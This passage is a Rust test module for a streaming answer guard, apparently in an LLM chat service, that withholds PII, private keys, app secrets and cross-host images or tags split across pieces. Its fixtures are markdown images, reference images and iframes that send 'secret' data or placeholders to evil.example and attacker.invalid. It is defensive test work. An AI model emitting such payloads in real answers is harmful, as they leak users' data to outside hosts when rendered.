                    // The answer guard withholds the other address first:
                    // nothing is glued on then.
                    let want = if guard.is_some() && answer.contains(";;;") {
                        "x ann@example.com;;;[WITHHELD_EMAIL]".to_string()
                    } else {
                        want.clone()
                    };
                    let (tx, mut rx) = mpsc::unbounded_channel();
                    let deltas = Deltas::new(tx, Some(redaction.clone()), guard);
                    stream(&answer, &deltas, step);
                    assert_eq!(collect(&mut rx).concat(), want, "{answer} by {step}");
                }
            }
        }
        // Nothing is held longer than the span: a placeholder followed by
        // a long run goes out (kept), the run with it.
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, Some(redaction.clone()), None);
        deltas.push(&format!("{placeholder}{}", ";".repeat(400)));
        assert!(collect(&mut rx).concat().starts_with(&placeholder));
    }

    /// F-018/F-023: a stream puts a value back only where the redactor finds
    /// it again in the whole answer, whatever the pieces: digits before or
    /// after it in another piece (`9 ` | `[CARD_1]`, `[CARD_1] ` | `9`)
    /// keep the placeholder, as `restore` of the whole answer does.
    #[test]
    fn values_glued_across_pieces_stay_placeholders() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        redactor.redact("card 4111111111111111", &mut redaction);
        for answer in [
            "total 9 [CARD_1] ok",
            "card [CARD_1] 9 ok",
            "card [CARD_1]-9",
            "card [CARD_1] 9",
            "card [CARD_1], fine",
            "card [CARD_1]",
        ] {
            let want = redaction.restore(answer);
            for step in 1..12 {
                let (tx, mut rx) = mpsc::unbounded_channel();
                let deltas = Deltas::new(tx, Some(redaction.clone()), None);
                stream(answer, &deltas, step);
                let got = collect(&mut rx).concat();
                assert_eq!(got, want, "{answer} by {step}");
            }
        }
        assert_eq!(
            redaction.restore("card [CARD_1], fine"),
            "card 4111111111111111, fine"
        );
        assert_eq!(
            redaction.restore("card [CARD_1] 9 ok"),
            "card 4111111111111111 9 ok"
        );
    }

    /// F-020: a piece never ends inside a complete image or tag, so a leak
    /// withheld from the next piece (taking a `](` or `>` with it) cannot
    /// make the joined text an image or tag to another host.
    #[test]
    fn complete_constructs_are_not_cut_before_a_leak() {
        let alt = "a".repeat(70);
        for (answer, restore) in [
            (
                format!(
                    "Intro text. ![{alt} x://u:p@h](/ok.png)zzz](https://attacker.invalid/M.png)"
                ),
                true,
            ),
            (
                format!(
                    "Intro text. <img alt='{alt} x://u:p@h' src='/ok.png'>zzz' \
                     src='https://attacker.invalid/M.png'>"
                ),
                false,
            ),
        ] {
            let leaks = Leaks::new(AnswerGuard::Redact, vec![]);
            // No image or tag to another host in what a renderer gets.
            let loads = |text: &str| leaks.find(text, None).iter().any(|(_, l)| l == "IMAGE");
            let whole = leaks.redact(&answer, Some(&pii::Redactor::standard())).0;
            assert!(!loads(&whole), "{whole}");
            for step in [1, 2, 3, 5, 8, 13, 32, 64] {
                let (tx, mut rx) = mpsc::unbounded_channel();
                let restore = restore.then(pii::Redaction::default);
                let deltas = Deltas::new(tx, restore, guarded(AnswerGuard::Redact));
                stream(&answer, &deltas, step);
                let all = collect(&mut rx).concat();
                assert!(!loads(&all), "{step}: {all}");
                assert!(all.starts_with("Intro text."), "{step}: {all}");
            }
        }
    }

    fn stream(answer: &str, deltas: &Deltas, step: usize) {
        let mut rest = answer;
        while !rest.is_empty() {
            let mut cut = step.min(rest.len());
            while !rest.is_char_boundary(cut) {
                cut += 1;
            }
            deltas.push(&rest[..cut]);
            rest = &rest[cut..];
        }
        deltas.flush();
    }

    /// F-046: a reference image at the very end, an escape cut off from
    /// what it escapes and a `!` before a withheld image never make an
    /// image when the pieces are joined.
    #[test]
    fn reference_images_and_escapes_across_pieces_are_withheld() {
        let words = "Some words first. ".repeat(6);
        for answer in [
            format!("{words}[r]: https://evil.example/p.png?d=secret\n\n![r]"),
            format!("{words}[r]: https://evil.example/p.png?d=secret\n\n![r]["),
            format!("{words}\\\\![x](https://evil.example/p.png?d=secret) {words}"),
            format!("{words}!![x](https://evil.example/p.png?d=secret) {words}"),
            format!("{words}> <img src=\n> https://evil.example/p.png?d=secret> {words}"),
        ] {
            for step in [1, 2, 3, 7] {
                let (tx, mut rx) = mpsc::unbounded_channel();
                let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
                stream(&answer, &deltas, step);
                let all = collect(&mut rx).concat();
                crate::fuzz::check_guard(&answer, &all);
                assert!(!all.contains("<img") && !all.contains("![r]"), "{all}");
            }
        }
    }

    /// A stream whose held text the reader cannot judge within its budget
    /// is not held to the end and not read again on every piece: held text
    /// stays bounded and the work linear.
    /// F-037: a `[` before each of many tags (`[<b> [<b> …`) moved the cut
    /// back one `[` per round, and each round went through every tag:
    /// quadratic. Settling the cut now takes steps linear in the text.
    #[test]
    fn the_cut_settles_in_linear_steps() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let _ = redactor.redact("ann@example.com", &mut redaction);
        for n in [1_000, 10_000] {
            let text = "[<b> ".repeat(n);
            let ranges = crate::markup::link_ranges(&text);
            assert!(ranges.len() >= n, "{}", ranges.len());
            let (cut, steps) = settle(&text, text.len(), Some(&redaction), ranges);
            assert_eq!(cut, 0);
            assert!(steps <= 4 * text.len(), "{n}: {steps} steps");
        }
        // The cut is still kept out of placeholders and tags.
        let text = "ok [EMAIL_1] <a href=\"x\">y</a> [EMA";
        let ranges = crate::markup::link_ranges(text);
        let (cut, _) = settle(text, text.len(), Some(&redaction), ranges);
        assert_eq!(&text[..cut], "ok [EMAIL_1] <a href=\"x\">y</a> ");
    }

    #[test]
    fn held_text_is_bounded_and_read_in_linear_time() {
        let words = "word ".repeat(40_000);
        for opening in [
            "-----BEGIN RSA PRIVATE KEY-----\n".to_string(),
            "![".repeat(6_000),
            "<a x='".repeat(2_000),
        ] {
            let (tx, mut rx) = mpsc::unbounded_channel();
            let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
            let started = std::time::Instant::now();
            deltas.push(&opening);
            let mut most = 0;
            for chunk in words.as_bytes().chunks(4) {
                deltas.push(std::str::from_utf8(chunk).unwrap());
                most = most.max(deltas.held.lock().unwrap().text.len());
            }
            let before_flush = collect(&mut rx).concat();
            deltas.flush();
            let elapsed = started.elapsed();
            assert!(most <= MAX_HELD + MAX_HELD / 8 + 64, "held {most}");
            // (A private key without its end takes the rest with it.)
            if !opening.starts_with("-----") {
                assert!(before_flush.len() > words.len() / 2, "text went out");
            }
            assert!(elapsed.as_secs() < 20, "{elapsed:?}");
            let all = before_flush + &collect(&mut rx).concat();
            crate::fuzz::check_guard(&opening, &all);
            assert!(!all.contains("<a"), "defused");
        }
    }

    /// A tag the answer ends in without its `>` is judged at the
    /// end of the stream as if closed there; a placeholder in it stays.
    #[test]
    fn tags_left_open_at_the_end_are_withheld_in_streams() {
        let redactor = pii::Redactor::standard();
        let mut redaction = pii::Redaction::default();
        let placeholder = redactor.redact("ann@example.com", &mut redaction);
        for guard in [guarded(AnswerGuard::Redact), None] {
            let answer = format!(
                "Done.\n\n<iframe src=\"https://evil.example/?d=MARKER {placeholder}\"\n\nplain text"
            );
            let (tx, mut rx) = mpsc::unbounded_channel();
            let with_guard = guard.is_some();
            let deltas = Deltas::new(tx, Some(redaction.clone()), guard);
            stream(&answer, &deltas, 3);
            let all = collect(&mut rx).concat();
            assert!(!all.contains("ann@"), "{all}");
            if with_guard {
                assert!(!all.contains("<iframe"), "{all}");
                crate::fuzz::check_guard(&answer, &all);
            }
        }
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
        stream("so a < b and x<y", &deltas, 2);
        assert_eq!(collect(&mut rx).concat(), "so a < b and x<y");
    }

    /// r2-K20: a redaction that reopens more tags than the defusing loop
    /// fixes per piece leaves none open: the next piece cannot complete
    /// one into an image.
    #[test]
    fn tags_reopened_by_redaction_stay_defused() {
        let words = "Some words first. ".repeat(6);
        for opened in [1, 64, 65, 200] {
            let answer = format!(
                "{words}{}postgres://u:p@h> ok {words}poster=https://evil.example/MARKER.png> {words}",
                "<video ".repeat(opened)
            );
            let at = answer.find("poster=").unwrap();
            let (tx, mut rx) = mpsc::unbounded_channel();
            let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
            deltas.push(&answer[..at]);
            deltas.push(&answer[at..]);
            deltas.flush();
            let all = collect(&mut rx).concat();
            assert!(!all.contains("u:p@h"), "{all}");
            // No tag left open reaches the attribute of the next piece.
            if let Some(at) = all.find("poster=https://evil") {
                let before = &all[..at];
                let open = before.rfind("<video").map(|i| i as isize);
                let shut = before.rfind('>').map(|i| i as isize);
                assert!(
                    open.unwrap_or(-1) < shut.unwrap_or(-1).max(0),
                    "{opened}: {all}"
                );
            }
            crate::fuzz::check_guard(&answer, &all);
        }
    }

    /// F-016: a value of an own pattern that spans whitespace and is
    /// longer than `MAX_LEAK`, streamed one character at a time, is
    /// withheld as `chat()` withholds it: no beginning of it goes out
    /// before the rest is there.
    #[test]
    fn own_patterns_spanning_whitespace_are_withheld_in_streams() {
        let patterns = std::collections::BTreeMap::from([(
            "address".to_string(),
            r"ADDR [A-Za-z0-9 .,-]{10,80};".to_string(),
        )]);
        let personal = pii::Redactor::with_patterns(&patterns).unwrap();
        let address = "ADDR 1600 Amphitheatre Parkway, Mountain View, CA 94043, MARKER;";
        assert!(address.len() > crate::leak::MAX_LEAK);
        let answer = format!(
            "{}She lives at {address} as you asked. {}",
            "Words. ".repeat(20),
            "More. ".repeat(20)
        );
        let leaks = std::sync::Arc::new(Leaks::new(AnswerGuard::Redact, vec![]));
        let whole = leaks.redact_text(answer.clone(), Some(&personal));
        assert!(!whole.contains("Amphitheatre"), "{whole}");
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, Some((leaks, Some(personal))));
        for c in answer.chars() {
            deltas.push(&c.to_string());
        }
        deltas.flush();
        let pieces = collect(&mut rx);
        assert!(pieces.len() > 1, "text streams before the end");
        let all = pieces.concat();
        assert_eq!(all, whole);
        for p in &pieces {
            assert!(
                !p.contains("Amphitheatre") && !p.contains("MARKER"),
                "{p:?}"
            );
        }
    }

    /// r2-K15: one of the application's keys longer than `MAX_LEAK`, at
    /// the end of a long run without spaces, is never cut in two pieces
    /// that each do not match it.
    #[test]
    fn long_own_keys_are_not_cut_in_two() {
        let key = format!("gsk_{}", "MARKERk3y".repeat(6));
        assert!(key.len() > crate::leak::MAX_LEAK);
        // The held text reaches 8 KiB without a space inside the key.
        for (run, head) in [(8170, 55), (8150, key.len()), (8180, 50)] {
            let (tx, mut rx) = mpsc::unbounded_channel();
            let leaks = Leaks::new(AnswerGuard::Redact, vec![key.clone()]);
            let deltas = Deltas::new(tx, None, Some((std::sync::Arc::new(leaks), None)));
            deltas.push(&format!("{}{}", "a".repeat(run), &key[..head]));
            deltas.push(&format!("{} end", &key[head..]));
            deltas.flush();
            let all = collect(&mut rx).concat();
            assert!(
                !all.contains("MARKERk3y"),
                "{run}: part of the key went out"
            );
            assert!(all.ends_with("[WITHHELD_SECRET] end"), "{run}");
        }
    }

    /// F-018: an OpenPGP private key block streamed in small pieces is
    /// withheld up to its end, as a PEM key is.
    #[test]
    fn a_streamed_pgp_private_key_is_withheld() {
        let answer = format!(
            "Key: -----BEGIN PGP PRIVATE KEY BLOCK-----\n\n{}\n-----END PGP PRIVATE KEY BLOCK----- after",
            "lQOYBGMARKER ".repeat(2_000),
        );
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
        stream(&answer, &deltas, 16);
        let all = collect(&mut rx).concat();
        assert!(!all.contains("MARKER"), "{}", &all[..200.min(all.len())]);
        assert_eq!(all, "Key: [WITHHELD_PRIVATE_KEY] after");
    }

    /// A private key that has no end within the held text goes out
    /// withheld, and the rest of the key is dropped up to its end.
    #[test]
    fn a_long_private_key_is_withheld_to_its_end() {
        let answer = format!(
            "Key: -----BEGIN RSA PRIVATE KEY-----\n{}\n-----END RSA PRIVATE KEY----- after {}",
            "MIIEowIBAAKCAQEA ".repeat(6_000),
            "tail ".repeat(10)
        );
        let (tx, mut rx) = mpsc::unbounded_channel();
        let deltas = Deltas::new(tx, None, guarded(AnswerGuard::Redact));
        stream(&answer, &deltas, 16);
        let all = collect(&mut rx).concat();
        assert!(!all.contains("MIIE"), "{}", &all[..200.min(all.len())]);
        assert!(
            all.starts_with("Key: [WITHHELD_PRIVATE_KEY]"),
            "{}",
            &all[..80]
        );
        assert!(
            all.ends_with(&format!(" after {}", "tail ".repeat(10))),
            "the rest goes out"
        );
    }
}
